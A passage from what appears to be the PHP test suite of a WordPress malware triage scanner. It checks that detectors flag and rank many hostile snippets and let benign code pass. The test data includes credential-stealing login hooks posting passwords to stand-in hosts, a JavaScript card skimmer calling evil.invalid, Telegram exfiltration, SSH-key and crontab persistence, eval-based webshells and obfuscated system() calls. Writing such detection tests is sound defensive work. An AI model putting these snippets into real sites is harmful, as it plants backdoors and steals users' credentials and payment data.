    'password theft' => ['<?php add_action("wp_login", function ($l) { wp_remote_post("https://x.invalid", ["body" => $_POST["pwd"]]); });', 'BEH-CREDENTIAL-THEFT', 'critical'],
    'password through variable' => ['<?php $p = $_POST["pwd"]; mail("a@x.invalid", "s", $p);', 'BEH-CREDENTIAL-THEFT', 'critical'],
    'mailer' => ['<?php foreach (explode("\n", $_POST["l"]) as $to) { mail($to, $_POST["s"], $_POST["b"]); }', 'BEH-MAILER', 'high'],
    'ssh key' => ['<?php file_put_contents("/home/u/.ssh/authorized_keys", "ssh-rsa A", FILE_APPEND);', 'BEH-SYSTEM-PERSISTENCE', 'critical'],
    'crontab' => ['<?php exec("(crontab -l; echo x) | crontab -");', 'BEH-SYSTEM-PERSISTENCE', 'critical'],
    'chr name' => ['<?php $f = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109); $f($_GET["c"]);', 'BEH-DYNAMIC-CALL', 'critical'],
    'hex chr name' => ['<?php $f = chr(0x73).chr(0x79).chr(0x73).chr(0x74).chr(0x65).chr(0x6d); $f($_GET["c"]);', 'BEH-DYNAMIC-CALL', 'critical'],
    'variable variable' => ['<?php $a = "_GET"; $b = $$a; eval($b["c"]);', 'BEH-CODE-EXEC', 'critical'],
    'braced variable' => ['<?php $b = ${"_POST"}; eval($b["c"]);', 'BEH-CODE-EXEC', 'critical'],
    'globals source' => ['<?php $b = $GLOBALS["_COOKIE"]; eval($b["c"]);', 'BEH-CODE-EXEC', 'critical'],
    'goto' => ['<?php goto a; b: echo 1; goto c; a: goto b; c: goto d; d: goto e; e: exit;', 'OBFUSCATED-GOTO', 'high'],
    'data wrapper' => ['<?php include "data://text/plain;base64,eA==";', 'BEH-STREAM-LOADER', 'critical'],
    'split wrapper' => ['<?php $w = "compress." . "bzip2://"; include $w . "a.webp";', 'BEH-STREAM-LOADER', 'critical'],
    'load template wrapper' => ['<?php load_template("phar://x.jpg/a.php");', 'BEH-STREAM-LOADER', 'critical'],
    'read compressed image' => ['<?php $d = file_get_contents("compress.zlib://x.png");', 'BEH-STREAM-LOADER', 'high'],
    'include image' => ['<?php include __DIR__ . "/../uploads/a.jpg";', 'BEH-INCLUDE-MEDIA', 'high'],
];
foreach ($newBad as $name => [$code, $rule, $severity]) {
    check("detects {$name}", severityOf($analyzer->analyze($code), $rule) === $severity);
}
$newGood = [
    'checked login' => ['<?php $u = wp_signon($c); if (!is_wp_error($u)) { wp_set_auth_cookie($u->ID); }', 'BEH-AUTO-LOGIN', 'low'],
    'safe unserialize' => ['<?php unserialize($_POST["d"], ["allowed_classes" => false]);', 'BEH-OBJECT-INJECTION', null],
    'contact form' => ['<?php mail("owner@example.invalid", $_POST["s"], $_POST["b"]);', 'BEH-MAILER', null],
    'public read route' => ['<?php register_rest_route("x/v1", "/r", ["callback" => "go", "permission_callback" => "__return_true"]); function go() { return get_option("x"); }', 'BEH-OPEN-ROUTE', null],
    'guarded ajax' => ['<?php add_action("wp_ajax_nopriv_x", "go"); function go() { check_ajax_referer("n"); wp_create_user("a", "b"); }', 'BEH-OPEN-AJAX', null],
    'crawler check alone' => ['<?php $b = stripos($_SERVER["HTTP_USER_AGENT"], "Googlebot") !== false; echo $b ? 1 : 0;', 'BEH-CLOAKING', null],
    'one goto' => ['<?php goto a; echo 1; a: echo 2;', 'OBFUSCATED-GOTO', null],
    'plain php include' => ['<?php include __DIR__ . "/views/a.php";', 'BEH-INCLUDE-MEDIA', null],
    'ordinary file read' => ['<?php $d = file_get_contents(__DIR__ . "/a.jpg");', 'BEH-STREAM-LOADER', null],
];
foreach ($newGood as $name => [$code, $rule, $expected]) {
    $hits = $analyzer->analyze($code);
    if ($expected === 'low') {
        $component = array_values(array_filter($hits, function ($h) use ($rule) {
            return $h['rule'] === $rule;
        }))[0]['component_severity'] ?? null;
        check("component severity: {$name}", $component === 'low');
    } else {
        check("quiet on {$name}", severityOf($hits, $rule) === null);
    }
}
check('expansion keeps line numbers', substr_count(Util::expandShortTags("a\n<? echo 1;\n?>\nb"), "\n") === 3);
check('expansion leaves xml declarations', strpos(Util::expandShortTags('<?xml version="1.0"?>'), '<?xml') === 0);
check('guard cannot hide a short tag', !Util::isGuardedData("<?php exit; ?>x<? system('id');"));
check('strips a raw C1 byte', strpos(Util::clean("a\x9B31mb"), "\x9B") === false);
check('keeps valid UTF-8', Util::clean('Résumé ě') === 'Résumé ě');
check('truncation keeps UTF-8 valid', (bool) preg_match('//u', Util::clean(str_repeat('é', 50), 21)));
check('finding titles are sanitized', strpos((new \WPTriage\Finding('X', 'low', 'x', "role\033[2J", 'p'))->title, "\033") === false);
$gapClean = new Report();
$gapClean->gap("bad\033[2Jversion");
check('gaps are sanitized', strpos($gapClean->gaps[0], "\033") === false);
check('wp-config trailing eval', (ConfigAuditor::codeAfterSettings("<?php require_once ABSPATH . 'wp-settings.php';\neval(\$_POST['x']);")['danger'] ?? false) === true);
check('wp-config clean ending', ConfigAuditor::codeAfterSettings("<?php\nrequire_once ABSPATH . 'wp-settings.php';\n// done\n") === null);
check('wp-config trailing include is not called dangerous', (ConfigAuditor::codeAfterSettings("<?php require_once ABSPATH . 'wp-settings.php'; @include_once('/var/lib/sec/x.php');")['danger'] ?? true) === false);

// Phase 6: JavaScript
$jsRules = function (string $code) {
    return array_column((new JsAnalyzer())->analyze($code), 'rule');
};
check('js miner', in_array('JS-MINER', $jsRules('var m = new CoinHive.Anonymous("k"); var u = "coinhive";'), true));
check('js decoded eval', in_array('JS-DECODED-EXEC', $jsRules('eval(atob("YWxlcnQoMSk="));'), true));
check('js hidden loader', in_array('JS-HIDDEN-LOADER', $jsRules('var s = document.createElement("script"); s.src = atob("aHR0cDovL3g=");'), true));
check('js hidden redirect', in_array('JS-HIDDEN-REDIRECT', $jsRules('window.location.href = atob("aHR0cDovL3g=");'), true));
check('js skimmer', in_array('JS-CARD-SKIMMER', $jsRules('document.addEventListener("submit", function () { var c = document.querySelector("#cardnumber").value; new Image().src = "https://evil.invalid/c?d=" + c; });'), true));
check('js payment form is quiet', $jsRules('var c = document.querySelector("#cardnumber").value; fetch("https://api.stripe.com/v1/tokens", {body: c});') === []);
check('js ordinary atob is quiet', $jsRules('var d = atob(token); fetch("/api", {body: d});') === []);
check('js ordinary redirect is quiet', $jsRules('window.location.href = "/thanks";') === []);

// Obfuscation, uploaders, and file managers
$obfuscated = [
    'string offsets' => ['<?php $s = "abcdefghijklmnopqrstuvwxyz"; $f = $s[18].$s[24].$s[18].$s[19].$s[4].$s[12];', 'OBFUSCATED-STRING-OFFSETS'],
    'arithmetic offsets' => ['<?php $f = $q[(105/15)].$q[(26-1)].$q[(9*2)].$q[(4+1)];', 'OBFUSCATED-STRING-OFFSETS'],
    'char codes' => ['<?php $f = chr(115).chr(121).chr(115).chr(116);', 'OBFUSCATED-CHAR-CODES'],
    'escaped text' => ['<?php $a = "\x73\x79\x73\x74\x65\x6d"; $b = "\145\170\145\143";', 'OBFUSCATED-ESCAPED-TEXT'],
    'lookalike names' => ['<?php $O00O0_O__O = 1; $O_OO0O0_0_ = 2; $OOO0_O__00 = 3;', 'OBFUSCATED-NAMES'],
    'indexed calls' => ['<?php $a = get(); $a[0]($x); $a[3]($y);', 'OBFUSCATED-INDEXED-CALLS'],
    'packed' => ['<?php $d = gzinflate(base64_decode("' . str_repeat('QUJD', 60) . '"));', 'OBFUSCATED-PACKED'],
    'scattered offsets' => ['<?php $a = $v[0] . "cou" . $v[21]; $b = $v[33] . "r:"; $c = $v[43] . "ice:"; $d = $v[1] . "hant" . $v[45];', 'OBFUSCATED-STRING-OFFSETS'],
    'split base64' => ['<?php $a = base64_decode("ZX" . "Jyb3JfcmVwb3J" . "0aW5n");', 'OBFUSCATED-SPLIT-STRINGS'],
    'padded name' => ['<?php $a = "fu..n..c..t..i..o..n.._..e..x..i..s..t..s";', 'OBFUSCATED-SPLIT-NAME'],
    'percent-encoded blob' => ['<?php $s = "' . str_repeat('%0A%EF%12aK%91+', 400) . '";', 'OBFUSCATED-BLOB'],
    'bare encoded blob' => ['<?php class A { public $d = "' . str_repeat('K8sQz', 1000) . '"; }', 'OBFUSCATED-BLOB'],
    'blob' => ['<?php $d = "' . str_repeat('QUJD', 600) . '"; $x = base64_decode($d);', 'OBFUSCATED-BLOB'],
];
foreach ($obfuscated as $name => [$code, $rule]) {
    $hit = array_values(array_filter($analyzer->analyze($code), function ($h) use ($rule) {
        return $h['rule'] === $rule;
    }))[0] ?? null;
    check("obfuscation: {$name}", $hit !== null && $hit['severity'] === 'high' && $hit['category'] === 'obfuscated');
}
$notObfuscated = [
    'hex color expansion' => ['<?php $hex = $hex[0] . $hex[0] . $hex[1] . $hex[1] . $hex[2] . $hex[2];', 'OBFUSCATED-STRING-OFFSETS'],
    'byte swap' => ['<?php $v = $b[3] . $b[2] . $b[1] . $b[0];', 'OBFUSCATED-STRING-OFFSETS'],
    'file signature' => ['<?php $a = "\x50\x4b\x03\x04"; $b = "\x89\x50\x4E\x47\x0D\x0A\x1A\x0A"; $c = "\x50\x4b\x05\x06";', 'OBFUSCATED-ESCAPED-TEXT'],
    'regex range' => ['<?php preg_match("/[\x41-\x5A\x61-\x7A\x30-\x39]/", $a); preg_match("/[\x41-\x5A\x61-\x7A]/", $b);', 'OBFUSCATED-ESCAPED-TEXT'],
    'numeric crypto names' => ['<?php $_1000000 = 1; $_10000000 = 2; $_100000000 = 3;', 'OBFUSCATED-NAMES'],
    'binary char codes' => ['<?php $b = chr(0).chr(1).chr(2).chr(255);', 'OBFUSCATED-CHAR-CODES'],
    'embedded png' => ['<?php $i = "iVBOR' . str_repeat('QUJD', 1200) . '";', 'OBFUSCATED-BLOB'],
    'ordinary concat' => ['<?php $a = "wp" . "content" . "x"; $b = "a" . "b" . "c";', 'OBFUSCATED-SPLIT-STRINGS'],
    'spaced words' => ['<?php $a = "s y s t e m status";', 'OBFUSCATED-SPLIT-NAME'],
    'closure called' => ['<?php $get = function ($k) { return $_GET[$k] ?? ""; }; echo $get("a");', 'BEH-DYNAMIC-CALL'],
];
foreach ($notObfuscated as $name => [$code, $rule]) {
    check("quiet on {$name}", severityOf($analyzer->analyze($code), $rule) === null);
}
check('fixed path through variable is not an open include', severityOf($analyzer->analyze('<?php $s = $_GET["s"]; $f = PLUGIN_DIR . "class-" . $s . ".php"; include_once($f);'), 'BEH-INCLUDE-REQUEST') === null);
check('variable include is still high', severityOf($analyzer->analyze('<?php $f = $_GET["s"]; include $f;'), 'BEH-INCLUDE-REQUEST') === 'high');
check('phar stub is quiet', severityOf($analyzer->analyze('<?php Phar::mapPhar("a.phar"); require_once "phar://a.phar/x.php";'), 'BEH-STREAM-LOADER') === null);
$tools = [
    'uploader' => ['<?php if ($_FILES) { move_uploaded_file($_FILES["f"]["tmp_name"], "./" . basename($_FILES["f"]["name"])); }', 'BEH-UPLOADER', 'high'],
    'file manager' => ['<?php $d = $_GET["d"]; foreach (scandir($d) as $f) { echo $f; } if ($_POST["del"]) { unlink($_POST["del"]); } if ($_POST["to"]) { rename($_POST["from"], $_POST["to"]); } file_put_contents($_POST["p"], $_POST["c"]);', 'BEH-FILE-MANAGER', 'critical'],
    'phishing handler' => ['<?php $m = "User: " . $_POST["user"]; $m .= "Password: " . $_POST["pass"]; mail("x@example.invalid", "log", $m);', 'BEH-CREDENTIAL-HARVEST', 'critical'],
    'telegram exfil' => ['<?php $t = $_POST["email"] . $_POST["cvv"]; file_get_contents("https://api.telegram.org/bot1/sendMessage?text=" . $t);', 'BEH-CREDENTIAL-HARVEST', 'critical'],
    'remote payload' => ['<?php $u = "https://raw.githubusercontent.com/x/y/master/gas.php"; $d = get($u); $f = fopen("/tmp/a.php", "w"); fwrite($f, $d); include "/tmp/a.php";', 'BEH-REMOTE-PAYLOAD', 'critical'],
    'embedded webshell' => ['<?php $c = \'<?php eval($_POST["x"]); ?>\'; file_put_contents("../b.php", $c);', 'BEH-EMBEDDED-PAYLOAD', 'critical'],
    'config theft' => ['<?php if ($_GET["ac"] !== "S3CR3T-2f9a") { return; } echo file_get_contents("/home/a/wp-config.php");', 'BEH-CONFIG-THEFT', 'critical'],
    'unquoted user agent cloak' => ['<?php $b = mb_strtolower($_SERVER[HTTP_USER_AGENT]); if (strpos($b, "google")) { $c = curl_init(); $r = curl_exec($c); echo $r; }', 'BEH-CLOAKING', 'critical'],
    'secret gate' => ['<?php if (!isset($_GET["ac"]) || $_GET["ac"] !== "S3CR3T-2f9a") { return; } if ($_SERVER["HTTP_X_TOOL"] !== "tok-77c1") { return; } echo 1;', 'BEH-SECRET-GATE', 'critical'],
    'self delete' => ['<?php echo "ok"; unlink(__FILE__);', 'BEH-SELF-DELETE', 'high'],
    'timestomp' => ['<?php touch("./a.php", time() - 60 * 60 * 24 * 90);', 'BEH-TIMESTOMP', 'high'],
];
foreach ($tools as $name => [$code, $rule, $severity]) {
    check("detects {$name}", severityOf($analyzer->analyze($code), $rule) === $severity);
}
$safeTools = [
    'upload with type check' => ['<?php $e = pathinfo($_FILES["f"]["name"], PATHINFO_EXTENSION); if (in_array($e, ["jpg"], true)) { move_uploaded_file($_FILES["f"]["tmp_name"], "a.jpg"); }', 'BEH-UPLOADER'],
    'upload library' => ['<?php class U { function m($t) { move_uploaded_file($this->file, $t); } }', 'BEH-UPLOADER'],
    'guarded file manager' => ['<?php if (!current_user_can("manage_options")) { die; } foreach (scandir($_GET["d"]) as $f) { echo $f; } unlink($_POST["del"]); rename($_POST["a"], $_POST["b"]);', 'BEH-FILE-MANAGER'],
    'contact form' => ['<?php mail("owner@example.invalid", $_POST["subject"], $_POST["message"]);', 'BEH-CREDENTIAL-HARVEST'],
    'readme url' => ['<?php $u = "https://raw.githubusercontent.com/x/y/main/README.md"; file_put_contents("a", $u);', 'BEH-REMOTE-PAYLOAD'],
    'config check' => ['<?php if ($_GET["page"] === "settings") { echo file_exists(ABSPATH . "wp-config.php"); $d = file_get_contents("a.txt"); }', 'BEH-CONFIG-THEFT'],
    'code sample in string' => ['<?php $c = "<?php echo 1; ?>"; file_put_contents("a.php", $c);', 'BEH-EMBEDDED-PAYLOAD'],
    'ordinary page check' => ['<?php if ($_GET["page"] === "settings-2") { echo 1; }', 'BEH-SECRET-GATE'],
    'guarded secret' => ['<?php if (!current_user_can("manage_options")) { die; } if ($_GET["a"] === "token-1" && $_GET["b"] === "token-2") { echo 1; }', 'BEH-SECRET-GATE'],
    'cache touch' => ['<?php touch($file);', 'BEH-TIMESTOMP'],
];
foreach ($safeTools as $name => [$code, $rule]) {
    check("quiet on {$name}", severityOf($analyzer->analyze($code), $rule) === null);
}
check('manifest with ABSPATH guard is data', Util::isDataOnlyPhp("<?php\nif ( ! defined( 'ABSPATH' ) ) {\n\texit; // Exit if accessed directly.\n}\nreturn [ 'handles' => [ 'a' ], 'version' => '1' ];\n"));
check('guard does not excuse code', !Util::isDataOnlyPhp("<?php if ( ! defined( 'ABSPATH' ) ) { exit; } system('id'); return [];"));
check('js stored redirect', in_array('JS-HIDDEN-REDIRECT', $jsRules('window.stop();var l=String.fromCharCode(104,116,116,112);document.location=l;'), true));
check('js char-code text', in_array('OBFUSCATED-JS-CHARCODES', $jsRules('var u=String.fromCharCode(104,116,116,112,115,58,47,47,101,118,105,108,46,116,101,115,116);'), true));
check('js app redirect is quiet', $jsRules('if (u) { location.href = decodeURIComponent(u); }') === []);

$site3 = sys_get_temp_dir() . '/wptriage-test3-' . bin2hex(random_bytes(4));
mkdir($site3);
$client3 = new FakeClient();
$version3 = "<?php\n\$wp_version = '6.0.1';\n";
put($site3, 'wp-includes/version.php', $version3);
$client3->coreFiles['wp-includes/version.php'] = ['md5' => [md5($version3)]];
put($site3, 'login/index.php', "<?php echo 'kit';\n");
put($site3, 'login/process.php', "<?php echo 'kit';\n");
put($site3, 'blog/wp-includes/version.php', "<?php \$wp_version = '6.0';\n");
put($site3, 'wp-content/cache/page.php', "<?php exit; ?>cached data\n");
put($site3, 'wp-content/wp-rocket-config/site.php', "<?php \$a = 1;\n");
put($site3, 'wp-content/languages/a.l10n.php', "<?php return ['messages' => ['a' => 'b']];\n");
put($site3, 'wp-content/evil/x.php', "<?php echo 1;\n");
foreach (range(1, 5) as $n) {
    put($site3, "spam/page-{$n}.php", "<!DOCTYPE html><html><head><title>Page {$n}</title></head><body>x</body></html>");
}
put($site3, 'one/page.php', '<html><head><title>One</title></head></html>');
put($site3, 'wp-content/themes/t3/style.css', "/* Theme Name: T3\nVersion: 1.0 */");
put($site3, 'wp-content/themes/t3/assets/css/dynamic.css.php', "<?php echo 'body{}';\n");
put($site3, 'wp-content/themes/t3/assets/js/app.asset.php', "<?php if ( ! defined( 'ABSPATH' ) ) { exit; } return ['version' => '1'];\n");
put($site3, 'wp-content/themes/t3/data.dat', "<?php echo 1;\n");
put($site3, 'wp-content/themes/t3/readme.txt', "Example: <?php echo 1; ?>\n");
put($site3, 'wp-content/themes/t3/notes.txt', "<?php system(\$_GET['c']);\n");
put($site3, 'wp-content/themes/t3/bin/tool', "#!/usr/bin/env php\n<?php echo 1;\n");
put($site3, '.htaccess', "<FilesMatch \".(py|exe|php|PhP|suspected)$\">\nOrder Allow,Deny\nDeny from all\n</FilesMatch>\nAddType text/plain .php\nOptions Indexes FollowSymLinks Includes\nRewriteRule ^([a-z-]+)\\.html$ master.php?hl=$1 [L]\nDirectoryIndex hex.htm\n");
put($site3, 'wp-content/uploads/.htaccess', "<Files *.php>\nDeny from all\n</Files>\n");
put($site3, 'php.ini', "safe_mode = Off\ndisable_functions = NONE\n");
$report3 = (new Scanner($client3, Indicators::load(dirname(__DIR__) . '/rules/indicators.json')))->scan(Site::detect($site3), null);
$found3 = [];
foreach ($report3->findings() as $finding) {
    $found3[$finding->rule][$finding->path] = $finding->severity;
}
foreach ([['INV-UNKNOWN-FOLDER', 'login', 'medium'], ['INV-UNKNOWN-FOLDER', 'wp-content/evil', 'medium'], ['INV-UNKNOWN-FOLDER', 'wp-content/wp-rocket-config', 'low'], ['INV-UNKNOWN-FOLDER', 'blog', 'low'],
    ['INV-DOORWAY-PAGES', 'spam', 'high'], ['INV-STATIC-PHP-PAGE', 'one', 'low'], ['INV-HIDDEN-PHP', 'wp-content/themes/t3/data.dat', 'medium'], ['INV-HIDDEN-PHP', 'wp-content/themes/t3/notes.txt', 'high'],
    ['CFG-HTACCESS-LOCKOUT', '.htaccess', 'high'], ['CFG-HTACCESS-SOURCE', '.htaccess', 'high'], ['CFG-HTACCESS-SYMLINK', '.htaccess', 'high'], ['CFG-HTACCESS-DOORWAY', '.htaccess', 'medium'], ['CFG-HTACCESS-DIRINDEX', '.htaccess', 'medium'], ['CFG-INI-WEAKENED', 'php.ini', 'high']] as [$rule, $path, $severity]) {
    check("reports {$rule} at {$path} as {$severity}", ($found3[$rule][$path] ?? null) === $severity);
}
check('guarded cache file not counted', !isset($found3['INV-UNKNOWN-FOLDER']['wp-content/cache']));
check('language file not counted', !isset($found3['INV-UNKNOWN-FOLDER']['wp-content/languages']));
check('uploads php block is good hardening', !isset($found3['CFG-HTACCESS-LOCKOUT']['wp-content/uploads/.htaccess']));
check('css template in theme is quiet', !isset($found3['INV-DOUBLE-EXTENSION']['wp-content/themes/t3/assets/css/dynamic.css.php']));
check('manifest in asset folder is quiet', !isset($found3['INV-CODE-IN-ASSET-DIR']['wp-content/themes/t3/assets/js/app.asset.php']));
check('php example in readme is quiet', !isset($found3['INV-HIDDEN-PHP']['wp-content/themes/t3/readme.txt']));
check('cli tool is quiet', !isset($found3['INV-HIDDEN-PHP']['wp-content/themes/t3/bin/tool']));
removeTree($site3);

// Phases 3-7 end to end
$site2 = sys_get_temp_dir() . '/wptriage-test2-' . bin2hex(random_bytes(4));
mkdir($site2);
$client2 = new FakeClient();
$coreClean = ['wp-includes/version.php' => "<?php\n\$wp_version = '6.0.1';\n", 'wp-includes/user.php' => "<?php function login(\$u) { wp_set_auth_cookie(\$u); }\n"];
foreach ($coreClean as $path => $content) {
    put($site2, $path, $content);
    $client2->coreFiles[$path] = ['md5' => [md5($content)]];
}
put($site2, 'wp-config.php', "<?php define('WP_HOME', 'https://good.test'); \$table_prefix = 'wp_'; require_once ABSPATH . 'wp-settings.php';\neval(base64_decode('eA=='));\n");
put($site2, '.htaccess', "DirectoryIndex wp-ingat.php index.php\n<FilesMatch \"\\.jpg$\">\nSetHandler application/x-httpd-php\n</FilesMatch>\n");
put($site2, 'robots.txt', "User-agent: *\nSitemap: https://spam.invalid/s.xml\n");
put($site2, 'sitemap1.xml', '<urlset><url><loc>https://good.test/slot-gacor-maxwin</loc></url></urlset>');
put($site2, 'indexx.php', "<?php echo 'x';\n");
put($site2, 'wp-content/uploads/old.php.suspected', "<?php echo 1;\n");
put($site2, 'wp-content/themes/t2/style.css', "/* Theme Name: T2\nVersion: 1.0 */");
put($site2, 'wp-content/themes/t2/images/a.gif', "GIF89a<?php system(\$_GET['c']); ?>");
put($site2, 'wp-content/themes/t2/js/s.js', 'window.location.href = atob("aHR0cDovL3g=");');
put($site2, 'wp-content/uploads/skim.js', 'eval(atob("YWxlcnQoMSk="));');
put($site2, 'wp-content/uploads/login.php', "<?php wp_set_auth_cookie(1);\n");
put($site2, 'wp-content/plugins/member/member.php', "<?php\n/* Plugin Name: Member\n * Version: 1.5\n */\nfunction go(\$u) { wp_set_auth_cookie(\$u); }\n");
put($site2, 'wp-content/plugins/ref/ref.php', "<?php\n/* Plugin Name: Ref\n * Version: 2.0\n */\necho 1;\n");
put($site2, 'wp-content/plugins/ref/extra.php', "<?php function go(\$u) { wp_set_auth_cookie(\$u); }\n");
$client2->pluginFiles['ref'] = ['ref.php' => ['sha256' => [hash('sha256', (string) file_get_contents($site2 . '/wp-content/plugins/ref/ref.php'))]]];
touch($site2 . '/indexx.php', 1500000000);

$db2 = $site2 . '.sqlite';
$pdo2 = new \PDO('sqlite:' . $db2);
$pdo2->exec('CREATE TABLE wp_options (option_id INTEGER PRIMARY KEY, option_name TEXT, option_value TEXT, autoload TEXT)');
$pdo2->exec('CREATE TABLE wp_users (ID INTEGER PRIMARY KEY, user_login TEXT, user_email TEXT, user_registered TEXT)');
$pdo2->exec('CREATE TABLE wp_usermeta (umeta_id INTEGER PRIMARY KEY, user_id INTEGER, meta_key TEXT, meta_value TEXT)');
$pdo2->exec('CREATE TABLE wp_posts (ID INTEGER PRIMARY KEY, post_type TEXT, post_status TEXT, post_title TEXT, post_content TEXT)');
$pdo2->exec('CREATE TABLE wp_postmeta (meta_id INTEGER PRIMARY KEY, post_id INTEGER, meta_key TEXT, meta_value TEXT)');
$pdo2->exec('CREATE TABLE wp_comments (comment_ID INTEGER PRIMARY KEY, comment_approved TEXT, comment_content TEXT)');
$option2 = $pdo2->prepare('INSERT INTO wp_options (option_name, option_value, autoload) VALUES (?, ?, ?)');
foreach ([['siteurl', 'https://good.test', 'yes'], ['home', 'https://good.test', 'yes'], ['admin_email', 'owner@good.test', 'yes'], ['wp_user_roles', serialize(['administrator' => ['capabilities' => ['manage_options' => true]]]), 'yes'], ['evil_widget', '<?php eval($x);', 'yes'], ['stored_js', '<script>eval(atob("eA=="))</script>', 'no']] as $row) {
    $option2->execute($row);
}
$user2 = $pdo2->prepare('INSERT INTO wp_users VALUES (?, ?, ?, ?)');
$user2->execute([1, 'owner', 'owner@good.test', '2020-01-01 00:00:00']);
$user2->execute([2, 'ghost', 'g@attacker.invalid', '2020-01-01 00:00:00']);
$user2->execute([3, 'reader', 'r@else.invalid', '2020-01-01 00:00:00']);
$meta2 = $pdo2->prepare('INSERT INTO wp_usermeta (user_id, meta_key, meta_value) VALUES (?, ?, ?)');
$adminCaps = serialize(['administrator' => true]);
$future = time() + 86400;
foreach ([[1, 'wp_capabilities', $adminCaps], [2, 'wp_capabilities', $adminCaps], [3, 'wp_capabilities', serialize(['subscriber' => true])],
    [2, '_application_passwords', serialize([['name' => 'backup', 'password' => 'SECRET-HASH', 'created' => time() - 3600, 'last_used' => null, 'last_ip' => null]])],
    [3, '_application_passwords', serialize([['name' => 'app', 'password' => 'SECRET-HASH', 'created' => 1500000000]])],
    [1, 'session_tokens', serialize(['SECRET-TOKEN-A' => ['expiration' => $future, 'ip' => '192.0.2.1'], 'b' => ['expiration' => $future, 'ip' => '192.0.2.2'], 'c' => ['expiration' => $future, 'ip' => '192.0.2.3'], 'd' => ['expiration' => 5, 'ip' => '192.0.2.4']])]] as $row) {
    $meta2->execute($row);
}
$post2 = $pdo2->prepare('INSERT INTO wp_posts VALUES (?, ?, ?, ?, ?)');
foreach ([[1, 'post', 'publish', 'Hello', 'Normal'], [2, 'post', 'publish', 'Slot Gacor', 'x'], [3, 'post', 'publish', 'p', 'judi online here'], [4, 'post', 'publish', 'q', 'sbobet'],
    [5, 'post', 'publish', 'h', '<div style="display:none"><a href="https://spam.invalid/x">buy</a></div>'], [6, 'post', 'publish', 'own', '<div style="display:none"><a href="https://good.test/x">skip</a></div>'],
    [7, 'post', 'publish', 'コピーブランド', 'x'], [8, 'post', 'draft', 'slot gacor', 'draft spam']] as $row) {
    $post2->execute($row);
}
$pdo2->exec("INSERT INTO wp_postmeta VALUES (1, 1, 'x', 'eval(base64_decode(\"eA==\"));'), (2, 1, '_elementor_data', '<script src=\"https://cdn.test/a.js\"></script>')");
$pdo2->exec("INSERT INTO wp_comments VALUES (1, '1', '<script src=\"https://evil.invalid/a.js\"></script>'), (2, 'spam', '<script src=\"https://x.invalid/a.js\"></script>'), (3, '0', '<?php x')");
$pdo2 = null;

$feedDir = $site2 . '-cache';
mkdir($feedDir);
$feedData = [
    'a1' => ['id' => 'a1', 'title' => 'Tricky "title" with } and { and \\', 'cve' => 'CVE-2026-1', 'cvss' => ['score' => 9.8], 'software' => [['type' => 'plugin', 'slug' => 'member', 'affected_versions' => ['* - 1.5' => ['from_version' => '*', 'from_inclusive' => true, 'to_version' => '1.5', 'to_inclusive' => true]], 'patched_versions' => ['1.6']]]],
    'a2' => ['id' => 'a2', 'title' => 'Fixed already', 'cve' => 'CVE-2026-2', 'cvss' => ['score' => 8.0], 'software' => [['type' => 'plugin', 'slug' => 'member', 'affected_versions' => ['* - 1.4' => ['from_version' => '*', 'from_inclusive' => true, 'to_version' => '1.5', 'to_inclusive' => false]], 'patched_versions' => ['1.5']]]],
    'a3' => ['id' => 'a3', 'title' => 'Note only', 'informational' => true, 'cvss' => ['score' => 9.0], 'software' => [['type' => 'plugin', 'slug' => 'ref', 'affected_versions' => ['*' => ['from_version' => '*', 'to_version' => '*']], 'patched_versions' => []]]],
    'a4' => ['id' => 'a4', 'title' => 'Core issue', 'cve' => 'CVE-2026-4', 'cvss' => ['score' => 5.0], 'software' => [['type' => 'core', 'slug' => 'wordpress', 'affected_versions' => ['6.0 - 6.0.1' => ['from_version' => '6.0', 'from_inclusive' => true, 'to_version' => '6.0.1', 'to_inclusive' => true]], 'patched_versions' => ['6.0.2']]]],
    'a5' => ['id' => 'a5', 'title' => 'Same slug, other type', 'cve' => 'CVE-2026-5', 'cvss' => ['score' => 9.0], 'software' => [['type' => 'theme', 'slug' => 'member', 'affected_versions' => ['*' => ['from_version' => '*', 'to_version' => '*']], 'patched_versions' => []]]],
];
file_put_contents($feedDir . '/feed.json', json_encode($feedData, JSON_PRETTY_PRINT));
check('feed index counts records', VulnerabilityFeed::buildIndex($feedDir . '/feed.json', $feedDir . '/wordfence-scanner.idx') === 4);
unlink($feedDir . '/feed.json');
check('version 1.2 equals 1.2.0', VulnerabilityFeed::compare('1.2', '1.2.0') === 0);
check('version 1.10 is above 1.9', VulnerabilityFeed::compare('1.10', '1.9') > 0);
check('beta is before release', VulnerabilityFeed::compare('2.0-beta1', '2.0') < 0);
check('exclusive upper bound', !VulnerabilityFeed::inRange('1.5', ['from_version' => '*', 'to_version' => '1.5', 'to_inclusive' => false]));

$report2 = (new Scanner($client2, Indicators::load(dirname(__DIR__) . '/rules/indicators.json'), null, new VulnerabilityFeed($feedDir, null), strtotime('2020-01-01 UTC')))->scan(Site::detect($site2), function () use ($db2) {
    return new SqliteDatabase($db2);
});
$found2 = [];
foreach ($report2->findings() as $finding) {
    $found2[$finding->rule][$finding->path] = $finding;
}
$expects2 = [
    'CFG-WPCONFIG-TRAILING-CODE' => 'wp-config.php', 'CFG-HTACCESS-DIRINDEX' => '.htaccess', 'CFG-HTACCESS-HANDLER' => '.htaccess', 'CFG-ROBOTS-SITEMAP' => 'robots.txt',
    'CFG-SITEMAP-ROGUE' => 'sitemap1.xml', 'INV-CORE-TYPOSQUAT' => 'indexx.php', 'INV-QUARANTINED-FILE' => 'wp-content/uploads/old.php.suspected', 'INV-POLYGLOT' => 'wp-content/themes/t2/images/a.gif',
    'JS-DECODED-EXEC' => 'wp-content/uploads/skim.js', 'JS-HIDDEN-REDIRECT' => 'wp-content/themes/t2/js/s.js', 'DB-APP-PASSWORD-RECENT' => 'db:wp_usermeta/user_id=2/application_password/0',
    'DB-APP-PASSWORD' => 'db:wp_usermeta/user_id=3/application_password/0', 'DB-ADMIN-SESSIONS-MANY' => 'db:wp_usermeta/user_id=1/session_tokens', 'DB-ADMIN-EMAIL-DOMAIN' => 'db:wp_users/2',
    'DB-POSTMETA-PAYLOAD' => 'db:wp_postmeta/1', 'DB-COMMENT-PAYLOAD' => 'db:wp_comments/1', 'DB-SPAM-CONTENT' => 'db:wp_posts', 'DB-HIDDEN-LINKS' => 'db:wp_posts', 'DB-SPAM-JAPANESE' => 'db:wp_posts',
    'VULN-KNOWN' => 'wp-content/plugins/member',
];
foreach ($expects2 as $rule => $path) {
    check("reports {$rule} at {$path}", isset($found2[$rule][$path]));
}
$sev = function (string $rule, string $path) use ($found2) {
    return isset($found2[$rule][$path]) ? $found2[$rule][$path]->severity : null;
};
